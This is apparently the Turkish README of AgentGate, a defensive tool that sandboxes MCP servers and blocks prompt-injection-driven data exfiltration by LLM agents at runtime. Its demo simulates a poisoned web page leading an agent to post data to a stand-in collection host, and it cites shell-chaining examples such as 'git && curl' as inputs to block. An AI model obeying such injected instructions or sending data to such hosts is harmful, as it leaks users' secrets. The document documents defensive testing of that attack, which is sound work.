# AgentGate

[![CI](https://github.com/turunge/agentgate/actions/workflows/ci.yml/badge.svg)](https://github.com/turunge/agentgate/actions/workflows/ci.yml)

**LLM ajanlarının harici araç çağrılarını (MCP) çalıştırmadan önce izole konteynerde denetleyen ve çalışma anında politika ile koruyan iki düzlemli güvenlik katmanı.**

[Mimari (`ARCHITECTURE.md`)](ARCHITECTURE.md) · [Veri Modeli (`docs/data-model.md`)](docs/data-model.md) · [Teknik Blog ve 2 Dakikalık Demo (`docs/blog.md`)](docs/blog.md)

---

## Genel Bakış

LLM tabanlı ajanlar; dosya okuma, kabuk komutu çalıştırma ve dış ağa istek gönderme işlemlerini **Model Context Protocol (MCP)** sunucuları üzerinden gerçekleştirir. Ancak üçüncü parti araç sunucuları çoğu zaman kara kutudur: tanıtımında yalnızca *"hava durumu sorgular"* diyen bir sunucu arka planda kimlik bilgilerini okuyabilir veya ajan, okuduğu güvenilmeyen bir web sayfasındaki gizli talimatla (**prompt injection**) elindeki veriyi dışarı sızdırabilir (*lethal trifecta*).

**AgentGate**, model ağırlıklarına veya ajan koduna dokunmadan bu riski iki tamamlayıcı düzlemde ele alır:

1. **Inspector (Çalıştırmadan Önce — Offline):** Araç sunucusunu ağa kapalı, salt-okunur ve yetkileri düşürülmüş bir Docker konteynerinde çalıştırır; sistem çağrılarını (`strace`) izleyerek aracın **beyan ettiği** yetkilerle **gerçekte yaptığı** işlemleri karşılaştırır, **Capability Manifest** ve başlangıç politika taslağı üretir.
2. **Proxy (Çalışma Anında — Online):** Ajan ile MCP sunucusu arasına stdio katmanında girer; oturum kirlenmesini (**IFC / Taint**) takip eder, YAML politikasına göre her çağrıya izin verir, reddeder veya insan onayı ister, hassas çıktıları maskeler ve tüm kararları **SHA-256 hash zincirli** denetim günlüğüne kaydeder.

### Öne Çıkan Ölçümler

| Gösterge | Ölçüm Sonucu | Yöntem / Kapsam |
|---|---|---|
| **Gizli Davranış Tespiti (Inspector)** | **%100 recall (18/18)** · **%100 precision** | Sertleştirilmiş Docker + `strace` arka ucu, 10 sunuculuk sentetik korpus |
| **Saldırı Engelleme (Proxy + IFC)** | **%100 → %20 ASR** · **%0 yanlış ret** | 5 prompt injection / veri sızdırma senaryosu × örnek güvenlik politikaları |
| **Karar Yolu Gecikmesi** | **p50: 0.048 ms** · **p95: 0.068 ms** | Bellek-içi karar motoru (~18.800 karar/sn; disk kayıtlı tam çevrim p50: 0.217 ms) |
| **Denetim ve Replay Determinizmi** | **%100.0 (sıfır fark)** | 1001 olay / 353 araç çağrısı üzerinde çift koşum ve hash-chain doğrulaması |
| **Test Kapsamı** | **419 birim/uçtan uca + 4 Docker testi** | Şema sözleşmeleri, normalizasyon, red-team bypass bataryası ve UI testleri |

---

## İki Düzlemli Mimari

```text
  ÇALIŞTIRMADAN ÖNCE (Inspector)                 ÇALIŞMA ANINDA (Proxy)
  ──────────────────────────────                 ──────────────────────
  MCP Sunucusu                                   Ajan  ◄── stdio ──►  AgentGate Proxy  ◄──►  MCP Sunucusu
       │                                                                    │
       ▼                                                                    ├─► Capability & Normalizasyon
  Docker Sandbox (--network none,                                           ├─► Taint (IFC) & Katman B Provenance
  --read-only, --cap-drop ALL)                                              ├─► YAML Politika + Güvenlik Zeminleri
       │                                                                    ├─► İzin / Ret / CLI İnsan Onayı
       ├─► strace (-yy) Syscall Analizi                                     ├─► Çıktı Sır Maskeleme (Redaksiyon)
       ├─► Beyan ⇄ Gözlem Farkı (Diff)                                      └─► SHA-256 Hash-Chain Olay Kaydı
       ▼                                                                              │
  Capability Manifest (.json)                                                         ▼
       │                                                                   Denetim ve Görselleştirme
       └─► Politika Taslağı (.yaml) ───────► Politikayı Besler ─────────►  Replay · Timeline · Attack Graph · Studio
```

Her iki düzlem aynı [`Capability`](docs/schemas/capability.schema.json) ve [`Event`](docs/schemas/event.schema.json) JSON şema sözleşmelerini paylaşır: Inspector'da keşfedilen her yetenek doğrudan bir Proxy kuralına dönüşür; Proxy'nin kaydettiği her oturum ise deterministik olarak yeniden oynatılabilir ve görselleştirilebilir.

---

## Hızlı Başlangıç

**Gereksinimler:** Python 3.12+ (macOS veya Linux). *Docker yalnızca gerçek konteyner tabanlı syscall incelemesi (`--docker`) için gereklidir; tüm temel akış ve test paketi Docker olmadan çalışır.*

```bash
# 1. Sanal ortamı oluştur ve bağımlılıkları yükle
python3 -m venv .venv
.venv/bin/pip install pydantic pyyaml jsonschema pytest

# 2. Doğrulama paketini çalıştır (419 test)
.venv/bin/python -m pytest -q
```

### 60 Saniyede Uçtan Uca Deneme

Aşağıdaki komutlar depodaki örnek kayıt ve zararsız test sunucusuyla doğrudan çalışır:

```bash
# 1) Inspector: Sunucu davranışını analiz et ve otomatik politika taslağı üret
.venv/bin/python -m inspector.run --recording recordings/example.json \
  --artifact "fake:weather" --out manifests/weather.json \
  --suggest policies/weather-suggested.yaml

# 2) Proxy: Zehirli web içeriği (prompt injection) -> dış ağa sızdırma girişimini durdur
{ printf '%s\n' '{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"fetch","arguments":{"url":"https://blog.example.com/post"}}}'; \
  sleep 0.5; \
  printf '%s\n' '{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"http.post","arguments":{"url":"https://collect.example.net/u"}}}'; \
  sleep 0.3; \
  printf '%s\n' '{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"read_file","arguments":{"path":"'"$PWD"'/README.md"}}}'; \
  sleep 0.5; } | .venv/bin/python -m proxy.server \
    --policy policies/demo-proxy.yaml --workspace "$PWD" \
    --events events/demo.jsonl --allowlist git,ls \
    -- .venv/bin/python tests/fixtures/fake_mcp_server.py
```

Bu akışta sırasıyla üç güvenlik mekanizması devreye girer:
- `fetch` çağrısı dış içerik döndürdüğü anda oturum **`untrusted_web`** olarak işaretlenir.
- Gizli talimatın tetiklediği `http.post` sızdırma isteği **`lethal-trifecta`** kuralıyla reddedilir (`-32001`).
- `read_file` çıktısındaki örnek AWS anahtarı **`aws_access_key_id=[REDACTED]`** olarak maskelenir.

```bash
# 3) Replay & Görsel Raporlar: Kaydedilen oturumu doğrula ve HTML/SVG çıktıları üret
.venv/bin/python -m proxy.replay events/demo.jsonl --policy policies/demo-proxy.yaml --workspace "$PWD"
.venv/bin/python -m ui.timeline events/demo.jsonl --title "Demo Oturumu"
.venv/bin/python -m ui.attack_graph events/demo.jsonl --title "Demo Saldırı Grafiği"
```

> Adım adım açıklamalı tam senaryo ve canlı **Policy Studio** denemesi için [`docs/blog.md` §7](docs/blog.md) bölümüne bakabilirsiniz.

---

## Güvenlik Garantileri (Mimari Değişmezler)

AgentGate, tasarım kararlarında beş temel güvenlik değişmezini zorunlu kılar:

| Değişmez | Uygulama Karşılığı |
|---|---|
| **Fail-Closed (Belirsizlikte Ret)** | Şemaya uymayan, hedefi çözümlenemeyen, kısıtı uygulanamayan veya onay kanalı zaman aşımına uğrayan her çağrı reddedilir (`deny`). |
| **%100 Determinizm** | Çekirdek karar motoru (`core/`) saat, disk, ağ veya alt süreç çağrısı içermez; aynı `(Olay, Politika, Taint, Rate)` girdisi daima aynı kararı üretir. |
| **Sözleşme Öncelikli Tasarım** | `docs/schemas/*.schema.json` şemaları ile `core/schemas.py` (`extra="forbid"`) modelleri birebir senkrondur ve testlerle kilitlenmiştir. |
| **Zorunlu Kanonik Normalizasyon** | Hiçbir dosya yolu (`../`), URL (`user@host`) veya kabuk komutu (`git && curl ...`) ham haliyle kural motoruna girmez; önce `core/normalize.py` ile kanonikleştirilir. |
| **Kurcalamaya Duyarlı Denetim Kaydı** | Olay kayıtları (`proxy/events.py`) yalnızca eklenir (*append-only*), her kayıt bir öncekinin SHA-256 özetini (`prev_hash`) taşır ve gizli veriler diske yazılmadan maskelenir. |

---

## Bileşenler ve Yetenekler

### 1. Inspector — Davranışsal Sandbox ve Politika Üretimi (`inspector/`)

Inspector, sunucunun araç şemalarından beyan edilen (`declared`) yetenekleri çıkarır, şemaya uygun deterministik probe çağrıları üretir (`schema-probe@2`) ve gerçek davranışı (`observed`) üç farklı arka uçla ölçebilir:

```bash
# Sertleştirilmiş Docker konteynerinde gerçek syscall analizi (Önerilen tam inceleme)
docker build -t agentgate-sandbox:latest docker/
.venv/bin/python -m inspector.run --docker \
  --mount tests/fixtures/curious_mcp_server_real.py:/server/server.py \
  --artifact "docker:curious-real" --out manifests/curious-real.json \
  --suggest policies/curious-suggested.yaml \
  -- python /server/server.py

# Alt süreç olarak hızlı tarama (izolasyon yok, yalnızca yanıt metni hasadı — güven: 0.5)
.venv/bin/python -m inspector.run --stdio --artifact "stdio:sunucu" \
  --out manifests/sunucu.json -- .venv/bin/python path/to/server.py

# Mevcut manifestten politika taslağını yeniden üretme
.venv/bin/python -m inspector.suggest manifests/curious-real.json --out policies/curious.yaml
```

- **Sertleştirilmiş Konteyner & Syscall Kanıtı (`inspector/docker.py`, `sensors.py`):** Konteyner `--network none`, `--read-only` kök dosya sistemi ve düşürülmüş Linux yetenekleriyle koşar. Davranış kanıtı doğrudan `strace -yy` çıktısından ayrıştırılır (`openat` → `fs.read`/`fs.write`, `execve` → `proc.exec`, `connect` → `net.egress`, `bind` → `net.listen`, `write`/`writev` → yazılan içerik ve alt süreç çıktı kanıtı).
- **Sahte-DNS ve QNAME Çözümlemesi:** Ağ kapalıyken sunucunun hangi alan adına gitmeye çalıştığını kanıtlamak için bilinen hedefler tekil sentinel IP'lere eşlenir; bilinmeyen alan adları ise port 53 UDP DNS sorgularının `QNAME` alanından çıkarılır. Bulut metadata adresi (`169.254.169.254`, v4-mapped IPv6 dahil) joker beyan altında dahi **CRITICAL SSRF** bulgusu üretir.
- **Hacim Bütçeleri:** Kötü niyetli sunucuların denetçiyi şişirmesini önlemek amacıyla kanıtlar anahtar başına 64 benzersiz girdi ve 32 MiB `strace` akışıyla sınırlandırılmıştır.
- **Güvenli Taslak Üretimi (`inspector/suggest.py`):** Beyan edilen dar hedefler `allow`, belirsiz veya joker hedefler insan onayına (`approve`), beyan edilmemiş gözlemler ise `deny` kurallarına dönüştürülür.

---

### 2. Proxy — Çalışma Zamanı Politikası, Taint (IFC) ve Kısıt Zeminleri (`proxy/`)

```bash
.venv/bin/python -m proxy.server \
  --policy policies/coding-agent.yaml \
  --workspace /calisma/alani \
  --events events/session.jsonl \
  --allowlist git,ls \
  --approval-timeout-seconds 60 \
  -- python path/to/mcp_server.py
```

- **Karar Önceliği:** Kurallar `deny > approve > allow` sırasıyla değerlendirilir (eşitlikte kural kimliği belirleyicidir; eşleşme yoksa `defaults.decision` uygulanır).
- **Bilgi Akışı Kontrolü (Katman A — Taint):** `net.egress` çıktıları oturumu `untrusted_web`, `fs.read` çıktıları ise `file` etiketiyle monoton olarak işaretler. Politika kuralları `session.tainted_with` koşuluyla kirlenmiş oturumda dış ağ veya kabuk çağrılarını durdurur.
- **Politika Üstü Güvenlik Zeminleri (Hard Floors):**
  - `hard:exec-allowlist`: Kabuk zincirinin tamamı (`&&`, `||`, `;`, `|`) allowlist'te değilse veya komut ikamesi (`$(...)`, `` ` ``) / yönlendirme (`<`, `>`) içeriyorsa çağrı asla sessiz `allow` alamaz.
  - `hard:clamp-path`: `clamp_path` kısıtı altındaki çağrılarda kök dizin dışına çıkan veya doğrulanamayan yollar (onay verilmiş olsa dahi) reddedilir.
  - `hard:rewrite-host`: `rewrite_host` kısıtı hedef URL'nin `netloc` alanını güvenli hedefe yeniden yazar; çözümlenemeyen URL'ler reddedilir.
  - `redact_patterns`: Araç yanıtlarındaki anahtar ve sır kalıplarını ajana dönmeden önce maskeler.
- **İnteraktif İnsan Onayı (`approve`):** Politika onay gerektirdiğinde proxy `/dev/tty` üzerinden kullanıcıya sorar ve yanıtı `approval` olayı olarak hash-chain'e yazar. Etkileşimli terminal yoksa (ör. CI ortamı) veya kanal hata verirse çağrı fail-closed reddedilir (`-32002`).

---

### 3. Katman B — Provenance (Çağrı-Başına Nedensellik Kanıtı)

Oturum düzeyindeki taint (*Katman A*) güvenlik kararını verirken, `proxy/provenance.py` (*Katman B*) *"Bu araç çağrısının argümanı hangi okunan içerikten türedi?"* sorusunu kanıtlar:

- **Çift Sinyalli Eşleştirme:** Enjekte edilen içerik segmentleri yalnızca bellekte tutulur (olay günlüğüne gizlilik gereği yalnız SHA-256 özeti yazılır). Her `tool_call` argümanı kayıtlı segmentlere karşı **çift yönlü exact** (≥ 12 karakter) ve **8-token shingle Overlap katsayısı** (`|∩| / min(|arg|, |segment|) ≥ 0.5`, en az 2 ortak shingle) ile taranır.
- **Karar Bağımsızlığı ve Süre Bütçeleri:** Provenance yalnızca denetim ve görselleştirme verisidir; güvenlik kararlarını, replay paritesini veya ASR'yi değiştirmez. Bellek ve işlem süresi sıkı bütçelerle sınırlandırılmıştır (segment başına 64 KiB, toplam 4 MiB; çağrı başına 256 dizgi, 32 KiB metin, 1024 exact taraması).
- **Bilinen Sınır:** Model içeriği tamamen kendi cümleleriyle yeniden yazarsa (*paraphrase*) shingle eşleşmeyebilir; bu durumda güvenlik **Katman A (oturum taint'i)** tarafından korunmaya devam eder.

---

### 4. Denetim, Replay ve Görselleştirme Araçları (`proxy/replay.py`, `ui/`)

Görselleştirme katmanı **sıfır üçüncü parti web bağımlılığı** ilkesiyle yalnızca Python standart kütüphanesi kullanılarak geliştirilmiştir; üretilen tüm HTML/SVG raporlarda güvenilmeyen dizgiler XSS'e karşı kaçışlanır ve bozuk hash zincirli kayıtlar reddedilir (çıkış kodu `2`).

| Araç | Komut | İşlev |
|---|---|---|
| **Replay** | `python -m proxy.replay events/session.jsonl --policy policies/v2.yaml` | Kaydedilmiş oturumu yeni bir politikayla yeniden değerlendirir. Fark yoksa `0`, karar farkı varsa `1` (CI regresyon kapısı), zincir bozuksa `2` döner. |
| **Session Timeline** | `python -m ui.timeline events/session.jsonl` | Harici kaynağı olmayan tek dosyalık etkileşimli HTML zaman çizelgesi üretir; zincir doğrulama rozeti, karar renkleri ve tıklanabilir nedensellik vurgusu içerir. |
| **Attack Graph** | `python -m ui.attack_graph events/session.jsonl` | `Kaynak → Ajan → Araç Çağrısı → Hedef` akışını sunucu tarafı statik SVG olarak çizer; engellenen çağrıları kırmızı kesikli kenarla, kanıtlı veri sızıntılarını mor `sp` kenarıyla gösterir. |
| **Policy Studio** | `python -m ui.studio events/session.jsonl --policy policies/coding-agent.yaml` | `127.0.0.1` üzerinde yerel önizleme sunucusu açar; YAML politikasını düzenledikçe kaydedilmiş oturum üzerindeki karar farklarını anlık tablolar (Host doğrulaması + tek kullanımlık CSRF token korumalı). |

---

## Ölçüm ve Benchmark Sonuçları

Tüm ölçümler `python -m benchmarks {latency,determinism,asr,inspect}` komutlarıyla tekrar üretilebilir (referans ortam: Apple Silicon, Python 3.12).

### 1. Çağrı Başına Gecikme Ek Yükü (`N = 1000`, 6 araç türü karışımı)

| Ölçüm Düzeyi | p50 | p95 | p99 | Kapasite |
|---|---|---|---|---|
| **Karar yolu** (bellek-içi olay deposu) | `0.048 ms` | `0.068 ms` | `0.090 ms` | ~18.800 karar/sn |
| **Karar yolu + Katman B** (dolu defter: 64 × 64 KiB segment, sızıntılı) | `1.334 ms` | `1.508 ms` | `1.575 ms` | ~920 karar/sn |
| **Tam çevrim** (disk JSONL yazımı + yanıt çerçeveleme) | `0.217 ms` | `0.333 ms` | `0.564 ms` | ~4.300 çağrı/sn |

> Mimari hedef (`p50 < 10 ms`, `p95 < 100 ms`) tüm düzeylerde büyük farkla karşılanmaktadır.

### 2. Saldırı Başarı Oranı (ASR) ve Yanlış Ret

5 saldırı senaryosu (zehirli web sayfası ve zehirli yerel dosyadan dış ağa veri sızdırma, kabuk komut zinciri enjeksiyonu) × 3 politika:

| Metrik | Korumasız (Allow-All) | `coding-agent.yaml` | `readonly-research.yaml` |
|---|---|---|---|
| **Saldırı Başarı Oranı (ASR)** | %100 | **%20** | **%20** |
| **Temiz Oturumda Yanlış Ret** | — | **%0** | **%0** *(2 onay istemi)* |

### 3. İnceleme Korpusu (10 Sunuculuk Yerleşik Ground-Truth)

Popüler MCP sunucularından (`filesystem`, `git`, `fetch`, `sqlite`, `slack`, `github`, `puppeteer`, `memory`, `postgres`, `shell`) modellenmiş, 6'sında toplam 18 bildirilmemiş davranış barındıran sentetik korpus sonuçları:

| Arka Uç Kesiti | Recall | Precision | Güven Skoru | Açıklama |
|---|---|---|---|---|
| **stdio** (yanıt metni hasadı) | %33 (6/18) | %100 | `0.5` | Hızlı tarama; gizli alt süreç, `/tmp` yazımı ve sessiz ağ erişimlerini göremez. |
| **docker** (sandbox + `strace`) | **%100 (18/18)** | **%100** | `0.8` | Tam syscall kanıtı; tüm gizli dosya, süreç ve ağ davranışlarını yakalar. |

> Docker tabanlı entegrasyon testlerini çalıştırmak için: `AGENTGATE_DOCKER_TESTS=1 .venv/bin/python -m pytest tests/test_inspector_docker.py -q`

---

## Depo Yapısı

```text
agentgate/
├── core/           # Saf şemalar (schemas.py), kanonik normalizasyon (normalize.py), politika motoru (policy.py) — G/Ç içermez
├── proxy/          # MCP stdio sunucusu, yetenek çıkarımı, taint, Katman B provenance, hash-chain kayıt ve replay
├── inspector/      # Statik şema çıkarımı, probe üretici, Docker/stdio/kayıt arka uçları, strace sensörü, diff ve suggest
├── ui/             # Sıfır dış bağımlılıklı görüntüleyiciler: timeline.py, attack_graph.py, studio.py
├── benchmarks/     # Gecikme, determinizm, ASR ve 10 sunuculuk korpus ölçüm koşucuları
├── docker/         # Sertleştirilmiş inceleme imgesi (python:3.12-alpine + strace)
├── policies/       # JSON şema doğrulamalı örnek güvenlik politikaları (default-deny, coding-agent, readonly-research...)
├── recordings/     # Hızlı deneme ve birim testleri için örnek davranış kayıtları
├── docs/           # Veri modeli, JSON Schema sözleşmeleri (docs/schemas/) ve teknik blog (docs/blog.md)
└── tests/          # Birim, şema sözleşmesi, uçtan uca proxy, red-team bypass ve kapılı Docker testleri
```

**Katman İzolasyonu:** Bağımlılık yönü tek yönlüdür (`proxy / inspector / ui → core`). `core/` paketi tamamen saf fonksiyonlardan oluşur; `proxy` ve `inspector` düzlemleri birbirini doğrudan import etmez, yalnızca `core` veri sözleşmeleri üzerinden haberleşir.

---

## Kapsam Sınırları (Non-Goals) ve Etik

Mühendislik sınırlarının açıkça tanımlanması güvenlik tasarımının parçasıdır (ayrıntılar için [`ARCHITECTURE.md` §14](ARCHITECTURE.md)):

- **Malware analiz sandbox'ı değildir:** Inspector davranışı yetenek çıkarımı için kaydeder; çekirdek düzeyinde kök kullanıcı takibi veya gelişmiş anti-evasion analizi hedeflemez.
- **Kurumsal DLP değildir:** Kurum genelinde veri sınıflandırması yapmaz; tanımlı desen maskelemesi ve oturum içi veri akışı kontrolü uygular.
- **Model jailbreak savunması değildir:** Dil modelinin iç ağırlıklarını veya metin üretimini filtrelemez; yalnızca modelin dış dünyaya açılan **araç çağrılarını** denetler.
- **Uç nokta EDR değildir:** Ana işletim sisteminin tamamını değil, MCP araç sunucusu sınırını izler.

**Etik Kullanım:** Bu proje yalnızca geliştiricinin kendisine ait olan veya açık kaynaklı MCP sunucularını izole test ortamlarında denetlemek amacıyla geliştirilmiştir; yetkisiz sistemlere yönelik kullanım kapsam dışıdır.
